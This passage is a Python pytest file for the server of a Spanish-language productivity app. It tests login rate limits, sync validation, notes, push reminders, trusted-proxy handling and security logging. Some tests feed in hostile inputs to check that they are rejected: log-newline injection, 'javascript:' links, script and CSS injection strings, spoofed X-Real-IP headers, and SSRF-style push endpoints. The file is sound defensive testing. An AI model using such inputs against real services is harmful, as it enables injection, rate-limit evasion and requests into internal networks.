        api.call("POST", "/api/auth/login", {"username": "ana", "password": "mala"}, token=None, headers={"X-Real-IP": f"10.0.2.{i}"})
    assert api.call("POST", "/api/auth/login", {"username": "ana", "password": "contraseña-larga"}, token=None)[0] == 200


def test_registro_de_errores_por_usuario_y_sin_saltos_en_el_log(tmp_path):
    from server.clientlog import ClientLog
    import server.clientlog as cl
    db = Database(str(tmp_path / "e.db"))
    lineas = []
    log = ClientLog(db, log=lineas.append)
    cl.KEEP, cl.MAX_PER_HOUR = 3, 100
    try:
        log.add(1, {"message": "de uno"})
        for i in range(5):
            log.add(2, {"message": f"falso\n[API] línea {i}"})
        assert len(log.recent(1)) == 1 and len(log.recent(2)) == 3
        assert all("\n" not in x for x in lineas)
    finally:
        cl.KEEP, cl.MAX_PER_HOUR = 300, 30


def test_migracion_marca_dueno_al_primer_usuario(tmp_path):
    import sqlite3
    path = str(tmp_path / "v3.db")
    db = Database(path)
    db.execute("INSERT INTO users(username, password_hash) VALUES ('primero', 'x'), ('segundo', 'y')")
    db.execute("UPDATE users SET role = NULL")
    db.execute("UPDATE meta SET value = '3' WHERE key = 'schema_version'")
    db.conn.close()
    db = Database(path)
    assert [r["role"] for r in db.query("SELECT role FROM users ORDER BY id")] == ["owner", None]
    sqlite3.connect(path).close()


def test_gastos_se_validan_en_el_servidor(api):
    api.login()
    T = "2026-01-01T12:00:00.000Z"
    gastos = [
        {"id": "g1", "amount": "65", "note": "café", "category": "comida", "createdAt": T, "updatedAt": T},
        {"id": "g2", "amount": "mucho", "note": "x", "updatedAt": T},
        {"id": "g3", "amount": True, "note": "x", "updatedAt": T},
        {"id": "g4", "amount": 10.257, "note": "  ", "category": "<script>", "impulse": "si", "updatedAt": T},
        {"id": "g5", "amount": -3, "updatedAt": T},
        {"id": "g6", "deleted": True, "updatedAt": T},
    ]
    data = api.call("POST", "/api/sync", {"modulos": {"expenses": gastos}})[1]
    por_id = {g["id"]: g for g in data["modulos"]["expenses"]}
    assert sorted(por_id) == ["g1", "g4", "g6"]
    assert por_id["g1"]["amount"] == 65
    assert (por_id["g4"]["amount"], por_id["g4"]["note"], por_id["g4"]["category"], por_id["g4"]["impulse"]) == (10.26, "Gasto", "otros", False)


def test_finanzas_ajustes_fijos_e_ingresos_se_validan(api):
    api.login()
    T = "2026-01-01T12:00:00.000Z"
    finance = [
        {"id": "ajustes", "moneda": "EUR", "gastoAlto": "40", "gastosNexus": "si", "tope": 800, "extra": 1, "updatedAt": T},
        {"id": "fijo1", "tipo": "fijo", "note": " Netflix ", "amount": 219, "dia": 5, "category": "ocio", "updatedAt": T},
        {"id": "fijo2", "tipo": "fijo", "note": "x", "amount": 10, "dia": 40, "updatedAt": T},
        {"id": "fijo3", "tipo": "fijo", "note": "", "amount": 10, "dia": 3, "updatedAt": T},
        {"id": "otro", "tipo": "raro", "updatedAt": T},
    ]
    gastos = [
        {"id": "i1", "amount": 15000, "note": "sueldo", "ingreso": True, "impulse": True, "askImpulse": True, "category": "comida", "updatedAt": T},
        {"id": "g1", "amount": 65, "note": "café", "ingreso": "si", "updatedAt": T},
    ]
    data = api.call("POST", "/api/sync", {"modulos": {"finance": finance, "expenses": gastos}})[1]["modulos"]
    por_id = {d["id"]: d for d in data["finance"]}
    assert sorted(por_id) == ["ajustes", "fijo1"]
    aj = por_id["ajustes"]
    assert (aj["moneda"], aj["gastoAlto"], aj["gastosNexus"], aj["tope"], "extra" in aj) == ("EUR", 40, False, 800, False)
    assert (por_id["fijo1"]["note"], por_id["fijo1"]["dia"]) == ("Netflix", 5)
    g = {d["id"]: d for d in data["expenses"]}
    assert (g["i1"]["ingreso"], g["i1"]["impulse"], g["i1"]["category"], "askImpulse" in g["i1"]) == (True, False, "otros", False)
    assert "ingreso" not in g["g1"]


def test_finanzas_suscripciones_y_presupuestos_se_validan(api):
    api.login()
    T = "2026-01-01T12:00:00.000Z"
    finance = [
        {"id": "ajustes", "presupuestos": {"comida": "3000", "ocio": -5, "raro": 9}, "updatedAt": T},
        {"id": "s1", "tipo": "fijo", "note": "Seguro", "amount": 6000, "dia": 10, "cada": 12, "inicio": "2026-03",
         "auto": False, "avisoDias": 7, "fin": "2027-01-15", "desde": "2026-12-13", "updatedAt": T},
        {"id": "s2", "tipo": "fijo", "note": "Gym", "amount": 300, "dia": 1, "cada": 5, "inicio": "2026-13",
         "auto": "no", "avisoDias": 2, "fin": "mañana", "updatedAt": T},
        {"id": "s3", "tipo": "fijo", "note": "Viejo", "amount": 99, "dia": 3, "updatedAt": T},
    ]
    data = api.call("POST", "/api/sync", {"modulos": {"finance": finance}})[1]["modulos"]
    d = {x["id"]: x for x in data["finance"]}
    assert d["ajustes"]["presupuestos"] == {"comida": 3000}
    s1 = d["s1"]
    assert (s1["cada"], s1["inicio"], s1["auto"], s1["avisoDias"], s1["fin"], s1["desde"]) == (12, "2026-03", False, 7, "2027-01-15", "2026-12-13")
    s2 = d["s2"]
    assert (s2["cada"], s2["auto"], "inicio" in s2, "avisoDias" in s2, "fin" in s2) == (1, True, False, False, False)
    assert (d["s3"]["cada"], d["s3"]["auto"]) == (1, True), "los fijos de antes siguen siendo mensuales y automáticos"


def test_finanzas_cuentas_simples_se_validan(api):
    api.login()
    T = "2026-01-01T12:00:00.000Z"
    gastos = [
        {"id": "g1", "amount": 65, "note": "café", "cuenta": "debito", "updatedAt": T},
        {"id": "g2", "amount": 65, "note": "café", "cuenta": "bitcoin", "updatedAt": T},
        {"id": "i1", "amount": 900, "note": "venta", "ingreso": True, "cuenta": "efectivo", "updatedAt": T},
    ]
    finance = [{"id": "ajustes", "cuentas": True, "updatedAt": T}]
    data = api.call("POST", "/api/sync", {"modulos": {"finance": finance, "expenses": gastos}})[1]["modulos"]
    g = {d["id"]: d for d in data["expenses"]}
    assert g["g1"]["cuenta"] == "debito"
    assert "cuenta" not in g["g2"] and "cuenta" not in g["i1"]
    assert data["finance"][0]["cuentas"] is True


def test_avisos_de_pagos_no_salen_si_ya_se_pago_o_se_quito(api):
    api.login()
    T = "2026-01-01T12:00:00.000Z"
    url = "/api/push/reminders/replace"
    at = int(time.time() * 1000) - 1000
    aviso = lambda tid: {"taskId": tid, "title": "Mañana toca pagar Luz", "body": "$450", "sendAt": at}  # noqa: E731
    enviados = []
    api.ctx.push.send_to_user = lambda uid, title, body, url=None, tag=None, **_: enviados.append((title, url))
    luz = {"id": "luz", "tipo": "fijo", "note": "Luz", "amount": 450, "dia": 10, "auto": False, "avisoDias": 1, "updatedAt": T}
    api.call("POST", "/api/sync", {"modulos": {"finance": [luz]}})
    assert api.call("POST", url, {"prefix": "pago:", "reminders": [aviso("pago:luz:2026-12")]})[0] == 200
    api.ctx.push.dispatch_due()
    assert enviados == [("⏰ Mañana toca pagar Luz", "./index.html#mod-finanzas")]
    # Pagado desde otro dispositivo: no se avisa
    api.call("POST", "/api/sync", {"modulos": {"expenses": [{"id": "f-luz-2027-01", "amount": 450, "note": "Luz", "updatedAt": T}]}})
    api.call("POST", url, {"prefix": "pago:", "reminders": [aviso("pago:luz:2027-01")]})
    api.ctx.push.dispatch_due()
    assert len(enviados) == 1
    # Quitado: tampoco
    api.call("POST", "/api/sync", {"modulos": {"finance": [{"id": "luz", "deleted": True, "updatedAt": "2026-02-01T12:00:00.000Z"}]}})
    api.call("POST", url, {"prefix": "pago:", "reminders": [aviso("pago:luz:fin")]})
    api.ctx.push.dispatch_due()
    assert len(enviados) == 1
    assert api.call("POST", url, {"prefix": "pago:", "reminders": [aviso("habito:x:1")]})[0] == 400


def test_notas_tope_cuenta_solo_vivos_papelera_y_vacios(api):
    from datetime import timedelta
    from server.db import iso, now
    from server.store import NOTA_ITEMS_MAX
    api.login()
    reciente = iso(now())
    viejo = iso(now() - timedelta(days=60))
    # Una lista reutilizada: muchas marcas de borrado antiguas no impiden guardar lo nuevo
    marcas = [{"id": f"m{i}", "text": "", "deleted": True, "updatedAt": viejo} for i in range(NOTA_ITEMS_MAX + 50)]
    nueva = {"id": "z", "text": "Café", "done": False, "updatedAt": reciente}
    vacio = {"id": "v", "text": "   ", "done": False, "updatedAt": reciente}
    lista = _lista(id="n7", updatedAt=reciente, metaAt=reciente)
    lista["items"] = marcas + [nueva, vacio]
    synced = next(n for n in api.call("POST", "/api/sync", {"notas": [lista]})[1]["notas"] if n["id"] == "n7")
    assert [i["id"] for i in synced["items"]] == ["z"]  # marcas antiguas limpias y el pendiente vacío no se guarda
    # Lista llena: el widget recibe un error claro en vez de un recorte silencioso
    llena = _lista(id="n8", items=[{"id": f"p{i}", "text": "x", "updatedAt": T1} for i in range(NOTA_ITEMS_MAX)])
    api.call("POST", "/api/notas", llena)
    status = api.call("POST", "/api/notas/n8/items", {"text": "uno más"})[0]
    assert status == 400
    # Papelera: no sale en la lista de los widgets; caducada (más de 7 días) se borra de verdad
    api.call("POST", "/api/notas", _lista(id="n5", trashedAt=reciente, updatedAt=reciente, metaAt=reciente))
    assert "n5" not in [n["id"] for n in api.call("GET", "/api/notas")[1]]
    api.call("POST", "/api/notas", _lista(id="n6", trashedAt=viejo, updatedAt=reciente, metaAt=reciente))
    todas = {n["id"]: n for n in api.call("GET", "/api/sync")[1]["notas"]}
    assert todas["n5"]["trashedAt"] and todas["n5"]["items"]
    assert todas["n6"]["deleted"] is True and todas["n6"]["items"] == [] and todas["n6"]["title"] == ""


def test_notas_mixtas_orden_aviso_y_enlaces(api):
    """Notas mixtas (texto y casillas), orden a mano, recordatorio y casillas convertidas en tarea/evento/nota."""
    from datetime import datetime, timezone
    api.login()
    aviso = "2026-12-20T09:00:00.000Z"
    mixta = _lista(id="n9", text="Para el viaje", orden=-1.5e12, avisoAt=aviso)
    mixta["items"][0]["ref"] = {"tipo": "tarea", "id": "t1", "proyecto": "p1", "otra": "x"}
    mixta["items"][1]["ref"] = {"tipo": "virus", "id": "x"}
    nota = next(n for n in api.call("POST", "/api/sync", {"notas": [mixta]})[1]["notas"] if n["id"] == "n9")
    assert nota["text"] == "Para el viaje" and [i["text"] for i in nota["items"]] == ["Pan", "Leche"]
    assert nota["orden"] == -1.5e12 and nota["avisoAt"] == aviso
    assert nota["items"][0]["ref"] == {"tipo": "tarea", "id": "t1", "proyecto": "p1"}
    assert "ref" not in nota["items"][1], "un enlace de tipo desconocido se descarta"
    # Un dispositivo con la app antigua (sin orden ni aviso) cambia el título: se conservan los dos
    antigua = _lista(id="n9", title="Viaje", text="Para el viaje", metaAt=T2, updatedAt=T2)
    nota = next(n for n in api.call("POST", "/api/sync", {"notas": [antigua]})[1]["notas"] if n["id"] == "n9")
    assert nota["title"] == "Viaje" and nota["orden"] == -1.5e12 and nota["avisoAt"] == aviso
    # Quitar el aviso (null) sí lo quita; valores raros se limpian
    quitar = _lista(id="n9", title="Viaje", text="Para el viaje", metaAt=T3, updatedAt=T3, avisoAt=None, orden="arriba")
    nota = next(n for n in api.call("POST", "/api/sync", {"notas": [quitar]})[1]["notas"] if n["id"] == "n9")
    assert nota["avisoAt"] is None and nota["orden"] is None

    # Avisos con prefijo «nota:»: no se envían si la nota cambió de hora, se archivó o se borró
    enviados = []
    api.ctx.push.send_to_user = lambda uid, title, body, url=None, tag=None, **_: enviados.append((title, url))
    url = "/api/push/reminders/replace"
    ms = int(datetime(2026, 12, 20, 9, tzinfo=timezone.utc).timestamp() * 1000)
    ahora_ms = int(time.time() * 1000)
    uno = lambda nid, at: {"prefix": "nota:", "reminders": [{"taskId": f"nota:{nid}:{at}", "title": "📝 Viaje", "sendAt": ahora_ms - 1000}]}  # noqa: E731
    api.call("POST", "/api/sync", {"notas": [_lista(id="n10", avisoAt=aviso)]})
    assert api.call("POST", url, uno("n10", ms))[0] == 200
    api.ctx.push.dispatch_due()
    assert enviados == [("⏰ 📝 Viaje", "./index.html#notas")]
    api.call("POST", url, uno("n10", ms + 60000))  # la hora cambió en otro dispositivo
    api.ctx.push.dispatch_due()
    api.call("POST", "/api/sync", {"notas": [_lista(id="n10", avisoAt=aviso, archived=True, metaAt=T2, updatedAt=T2)]})
    api.call("POST", url, uno("n10", ms))
    api.ctx.push.dispatch_due()
    assert len(enviados) == 1
    assert api.call("POST", url, {"prefix": "nota:", "reminders": [{"taskId": "evento:x:0", "title": "a", "sendAt": ahora_ms}]})[0] == 400


def test_notas_blocs_y_texto_largo(api):
    api.login()
    largo = "palabra " * 12_000  # ~96.000 caracteres: un documento largo cabe entero
    nota = _lista(id="n20", kind="nota", items=[], text=largo, bloc="  Viaje   a Lisboa ")
    guardada = next(n for n in api.call("POST", "/api/sync", {"notas": [nota]})[1]["notas"] if n["id"] == "n20")
    assert guardada["text"] == largo and guardada["bloc"] == "Viaje a Lisboa"
    antigua = _lista(id="n20", kind="nota", items=[], text="corto", metaAt=T2, updatedAt=T2)
    guardada = next(n for n in api.call("POST", "/api/sync", {"notas": [antigua]})[1]["notas"] if n["id"] == "n20")
    assert guardada["bloc"] == "Viaje a Lisboa", "la app antigua no borra el bloc"
    fuera = _lista(id="n20", kind="nota", items=[], text="corto", metaAt=T3, updatedAt=T3, bloc="")
    assert next(n for n in api.call("POST", "/api/sync", {"notas": [fuera]})[1]["notas"] if n["id"] == "n20")["bloc"] is None


def test_color_libre_en_notas_y_postits():
    from server.store import clean_nota, clean_lienzo
    base = {"id": "nc", "kind": "nota", "createdAt": "2026-01-01T10:00:00Z", "updatedAt": "2026-01-01T10:00:00Z"}
    assert clean_nota({**base, "color": "#a1b2c3"})["color"] == "#a1b2c3"
    assert clean_nota({**base, "color": "menta"})["color"] == "menta"
    for malo in ("#a1b2c3\n", "#ABC", "red;", "#a1b2c3; x", None, 5):
        assert clean_nota({**base, "color": malo})["color"] == "ninguno"
    doc = clean_lienzo({"id": "lienzo", "notes": [{"id": "p1", "color": "#123456"}, {"id": "p2", "color": "url(x)"}]})
    assert doc["notes"][0]["color"] == "#123456" and "color" not in doc["notes"][1]


def test_favoritos_se_validan_y_sincronizan(api):
    api.login()
    T = "2026-01-01T12:00:00.000Z"
    favs = [
        {"id": "f1", "tipo": "nota", "ref": "n1", "nombre": " Compras ", "icono": "🛒", "color": "#a1b2c3", "orden": 2, "extra": 1, "updatedAt": T},
        {"id": "f2", "tipo": "enlace", "ref": "https://example.com/x", "nombre": "Web", "color": "red;", "updatedAt": T},
        {"id": "f3", "tipo": "enlace", "ref": "javascript:alert(1)", "nombre": "Malo", "updatedAt": T},
        {"id": "f4", "tipo": "vista", "ref": "mod-finanzas", "nombre": "Finanzas", "updatedAt": T},
        {"id": "f5", "tipo": "vista", "ref": "nada", "nombre": "X", "updatedAt": T},
        {"id": "f6", "tipo": "raro", "ref": "a", "nombre": "X", "updatedAt": T},
        {"id": "f7", "tipo": "persona", "ref": "p1", "nombre": "", "updatedAt": T},
    ]
    data = api.call("POST", "/api/sync", {"modulos": {"favorites": favs}})[1]["modulos"]
    por_id = {d["id"]: d for d in data["favorites"]}
    assert sorted(por_id) == ["f1", "f2", "f4"]
    f1 = por_id["f1"]
    assert (f1["nombre"], f1["icono"], f1["color"], f1["orden"], "extra" in f1) == ("Compras", "🛒", "#a1b2c3", 2, False)
    assert por_id["f2"]["color"] == "" and por_id["f2"]["icono"] == "⭐"
    # Borrar viaja como marca
    data = api.call("POST", "/api/sync", {"modulos": {"favorites": [{"id": "f1", "deleted": True, "updatedAt": "2026-01-02T12:00:00.000Z"}]}})[1]["modulos"]
    assert {d["id"]: d for d in data["favorites"]}["f1"]["deleted"] is True


def test_vaciar_no_lo_deshace_otro_equipo(api):
    api.login()
    viejo = {"projects": [{"id": "p1", "name": "Antes", "updatedAt": "2026-01-01T00:00:00Z", "tasks": []}]}
    api.call("POST", "/api/sync", viejo)
    assert api.call("GET", "/api/sync")[1]["wipedAt"] is None
    visto = api.call("POST", "/api/sync", {"wipe": True}, headers={"X-Confirm-Wipe": "BORRAR-TODO"})[1]["wipedAt"]
    # Otro equipo que no se enteró vuelve a mandar lo de antes: se ignora y recibe la marca
    data = api.call("POST", "/api/sync", viejo)[1]
    assert data["projects"] == [] and data["wipedAt"] == visto
    # Ya enterado, lo nuevo sí entra
    nuevo = {"wipeSeen": visto, "projects": [{"id": "p2", "name": "Después", "tasks": []}]}
    assert [p["id"] for p in api.call("POST", "/api/sync", nuevo)[1]["projects"]] == ["p2"]


def test_usuarios_sin_distinguir_mayusculas(api, monkeypatch):
    monkeypatch.setenv("NEXUS_REGISTRO", "abierto")
    alta = lambda u, e: api.call("POST", "/api/auth/register", {"username": u, "email": e, "password": "x" * 10, "acceptTerms": True}, token=None)
    s, body, _ = alta("Luis", "l@ejemplo.com")
    assert s == 201 and body["userId"] > 1
    assert alta("luis", "otro@ejemplo.com")[0] == 400
    assert api.call("POST", "/api/auth/login", {"username": "LUIS", "password": "x" * 10}, token=None)[0] == 200
    api.login()
    assert api.call("POST", "/api/auth/credentials", {"currentPassword": "contraseña-larga", "newUsername": "LUIS"})[0] == 400


def test_rutas_con_contrasena_tienen_limite(api):
    api.login()
    for _ in range(5):
        assert api.call("POST", "/api/auth/credentials", {"currentPassword": "mala", "newUsername": "ana"})[0] == 400
    assert api.call("POST", "/api/auth/credentials", {"currentPassword": "contraseña-larga", "newUsername": "ana"})[0] == 429
    assert api.call("POST", "/api/auth/cuenta/borrar", {"password": "contraseña-larga"})[0] == 429


def test_codigo_del_dueno_es_dictable_y_avisa(api, monkeypatch):
    import re
    monkeypatch.setenv("NEXUS_REGISTRO", "abierto")
    s, eva, _ = api.call("POST", "/api/auth/register", {"username": "eva", "email": "e@ejemplo.com", "password": "x" * 10, "acceptTerms": True}, token=None)
    api.db.execute("UPDATE users SET email_verified_at = '2026-01-01T00:00:00Z' WHERE id = ?", (eva["userId"],))
    enviados = []
    monkeypatch.setattr(api_mail(), "enviar_sistema", lambda d, a, t: enviados.append((d, a, t)) or True)
    api.login()
    codigo = api.call("POST", f"/api/admin/cuentas/{eva['userId']}/restablecer", {})[1]["code"]
    assert re.fullmatch(r"[0-9a-f]{6}(-[0-9a-f]{6}){3}", codigo)
    assert enviados and enviados[0][0] == "e@ejemplo.com" and "ana" in enviados[0][2]


def api_mail():
    import nexus_service
    return nexus_service.mail_manager


def test_sesiones_cerradas_sin_red_llegan_por_sync_sin_duplicar(api):
    api.login()
    p = {"id": "p1", "name": "A", "updatedAt": T1, "logs": [], "tasks": []}
    api.call("POST", "/api/sync", {"projects": [p]})
    # Cierre con el mismo id en los dos lados
    log = api.call("POST", "/api/projects/p1/checkout", {"id": "l_cli1", "achievement": "hecho", "nextStep": "luego"})[1]
    assert log["id"] == "l_cli1"
    # Cierre hecho sin red: llega con el proyecto en el sync, aunque el servidor tenga una versión más nueva
    viejo = {"id": "p1", "name": "A", "updatedAt": "2020-01-01T00:00:00Z", "tasks": [],
             "logs": [{"id": "l_cli1", "date": T1, "achievement": "hecho", "nextStep": "luego"},
                      {"id": "l_sinred", "date": T1, "achievement": "offline", "nextStep": "x"}]}
    data = api.call("POST", "/api/sync", {"projects": [viejo]})[1]
    logs = data["projects"][0]["logs"]
    assert sorted(l["id"] for l in logs) == ["l_cli1", "l_sinred"]


def test_cierres_del_dia_se_sincronizan_validados(api):
    api.login()
    docs = [{"id": "2026-12-10", "hecho": "papeles", "manana": "banco", "at": T1, "updatedAt": T1},
            {"id": "no-es-dia", "hecho": "x", "updatedAt": T1}, {"id": "2026-12-11", "updatedAt": T1}]
    data = api.call("POST", "/api/sync", {"modulos": {"cierres": docs}})[1]["modulos"]["cierres"]
    assert [d["id"] for d in data] == ["2026-12-10"] and data[0]["hecho"] == "papeles" and data[0]["manana"] == "banco"

# ---------------- H6: X-Real-IP solo desde un proxy de confianza ----------------
def _ip_vista(ctx, socket_ip, real_ip):
    from server.app import AppHandler
    falso = type("H", (), {})()
    falso.ctx, falso.client_address, falso.headers = ctx, (socket_ip, 50000), {"X-Real-IP": real_ip}
    return AppHandler.client_ip(falso)


def test_x_real_ip_solo_desde_proxy_de_confianza(api):
    ctx = api.ctx
    # nginx en la red de Docker o en este equipo: se cree
    assert _ip_vista(ctx, "172.18.0.3", "203.0.113.7") == "203.0.113.7"
    assert _ip_vista(ctx, "127.0.0.1", "203.0.113.7") == "203.0.113.7"
    # Antes se creía a cualquier IP privada: alguien de la red de casa rotaba la cabecera y se saltaba el límite
    assert _ip_vista(ctx, "192.168.1.40", "10.0.0.1") == "192.168.1.40"
    assert _ip_vista(ctx, "10.20.0.5", "10.0.0.1") == "10.20.0.5"
    assert _ip_vista(ctx, "198.51.100.9", "10.0.0.1") == "198.51.100.9"


def test_proxies_de_confianza_configurables(monkeypatch):
    from server.app import proxies_de_confianza
    import ipaddress
    redes = proxies_de_confianza("192.168.1.10, 10.8.0.0/16, basura")
    assert ipaddress.ip_address("192.168.1.10") in redes[0] and ipaddress.ip_address("10.8.3.4") in redes[1]
    assert len(redes) == 2
    assert any(ipaddress.ip_address("172.20.0.2") in r for r in proxies_de_confianza(None))


# ---------------- H7: topes de lo que se manda a la IA ----------------
def test_ia_recorta_entradas_enormes(api, monkeypatch):
    import nexus_service
    api.login()
    visto = {}

    def espia(nombre):
        def fn(*args):
            visto[nombre] = args
            raise RuntimeError("basta con ver lo que llega a la IA")
        return fn

    for nombre in ("process_thought_with_gemini", "deconstruct_goal_with_gemini", "generate_reactivation_briefing"):
        monkeypatch.setattr(nexus_service, nombre, espia(nombre))

    def llamar(ruta, cuerpo):
        try:
            api.call("POST", ruta, cuerpo)
        except Exception:  # noqa: BLE001 — el espía corta la petición
            pass

    enorme = "a" * 1_500_000
    llamar("/api/nexus/thought", {"text": enorme})
    assert len(visto["process_thought_with_gemini"][0]) == nexus_service.MAX_PENSAMIENTO
    llamar("/api/nexus/deconstruct", {"goal": enorme})
    assert len(visto["deconstruct_goal_with_gemini"][0]) == nexus_service.MAX_META
    llamar("/api/nexus/reactivate", {"projectName": "b" * 500_000, "context": "c" * 500_000,
                                     "logs": [{"achievement": "d" * 1000}] * 500})
    nombre, contexto, logs = visto["generate_reactivation_briefing"]
    assert len(nombre) == 200 and len(contexto) == nexus_service.MAX_CONTEXTO
    assert len(logs) == nexus_service.MAX_LOGS and len(logs[0]["achievement"]) == nexus_service.MAX_TEXTO_LOG
    # Lo normal llega tal cual
    llamar("/api/nexus/thought", {"text": "  llamar al dentista  "})
    assert visto["process_thought_with_gemini"][0] == "llamar al dentista"


def test_ia_tope_diario_sumando_todas_las_cuentas(api):
    from server.auth import UsageLimiter
    api.login()
    api.ctx.ai_global_limiter = UsageLimiter(10 ** 9, 2)
    codigos = [api.call("POST", "/api/nexus/thought", {"text": "hola"})[0] for _ in range(3)]
    assert codigos == [200, 200, 429]


# ---------------- H8: suscripciones push ----------------
def test_push_solo_servicios_conocidos_y_sin_quitar_el_de_otra_cuenta(api, monkeypatch):
    api.login()
    ana = api.token
    sub = lambda ep, p="a", a="b", token="__default__": api.call(  # noqa: E731
        "POST", "/api/push/subscribe", {"endpoint": ep, "keys": {"p256dh": p, "auth": a}}, token=token)[0]
    # Antes valía cualquier https: el servidor hacía POST a la red interna
    assert sub("https://10.0.0.5:8443/x") == 400
    assert sub("https://fcm.googleapis.com.evil.example/x") == 400
    assert sub("https://fcm.googleapis.com:8443/x") == 400
    for ep in ("https://fcm.googleapis.com/fcm/send/1", "https://updates.push.services.mozilla.com/wpush/v2/x",
               "https://wns2-db5p.notify.windows.com/w/?token=x", "https://web.push.apple.com/abc"):
        assert sub(ep) == 200
    monkeypatch.setenv("NEXUS_PUSH_HOSTS", "push.miservidor.local")
    assert sub("https://push.miservidor.local/1") == 200

    # Otra cuenta no se queda el endpoint de Ana con solo conocerlo…
    monkeypatch.setenv("NEXUS_REGISTRO", "abierto")
    api.ctx.signup_limiter.per_minute = 100
    alta = {"username": "beto", "email": "beto@ejemplo.com", "password": "clave-larga-beto", "acceptTerms": True}
    beto = api.call("POST", "/api/auth/register", alta, token=None)[1]["token"]
    assert sub("https://fcm.googleapis.com/fcm/send/1", "otra", "clave", token=beto) == 400
    assert api.call("GET", "/api/push/public-key", token=ana)[1]["devices"] == 5
    # …pero el mismo navegador (mismas claves) sí pasa a la cuenta que entra en él
    assert sub("https://fcm.googleapis.com/fcm/send/1", token=beto) == 200
    assert api.call("GET", "/api/push/public-key", token=beto)[1]["devices"] == 1


# ---------------- H9: registro de eventos de seguridad y alerta ----------------
def test_registro_de_seguridad_sin_secretos_y_alerta_al_dueno(api):
    lineas = []
    api.ctx.seguridad.log = lineas.append
    api.ctx.seguridad.umbral = 3
    api.login()
    api.call("POST", "/api/push/subscribe", {"endpoint": "https://fcm.googleapis.com/fcm/send/d", "keys": {"p256dh": "a", "auth": "b"}})
    api.call("POST", "/api/auth/login", {"username": "Ana", "password": "secreto-que-no-sale"}, token=None,
             headers={"X-Real-IP": "203.0.113.5"})
    eventos = [json.loads(l.split(" ", 1)[1]) for l in lineas]
    assert {"evento": "login", "status": 200} .items() <= eventos[0].items()
    fallo = eventos[-1]
    assert fallo["evento"] == "login" and fallo["status"] == 401 and fallo["usuario"] == "ana" and fallo["ip"] == "203.0.113.5"
    assert not any("secreto-que-no-sale" in l or "contraseña-larga" in l for l in lineas)
    # Acciones del dueño y vaciado también quedan apuntadas, con la cuenta y no el contenido
    api.call("POST", "/api/admin/invitaciones")
    api.call("POST", "/api/sync", {"wipe": True}, headers={"X-Confirm-Wipe": "BORRAR-TODO"})
    api.call("POST", "/api/sync", {"projects": []})  # sincronizar normal no es un evento
    nombres = [json.loads(l.split(" ", 1)[1])["evento"] for l in lineas]
    assert nombres[-2:] == ["admin_invitacion", "vaciar_datos"]
    # Ráfaga de fallos → un aviso push al dueño (y solo uno por hora)
    for i in range(6):
        api.call("POST", "/api/auth/login", {"username": f"x{i}", "password": "mal"}, token=None, headers={"X-Real-IP": f"203.0.113.{10 + i}"})
    alertas = [p for _, p in api.sender.sent if "intentos de entrar fallidos" in p["title"]]
    assert len(alertas) == 1
    assert any('"alerta"' in l for l in lineas)
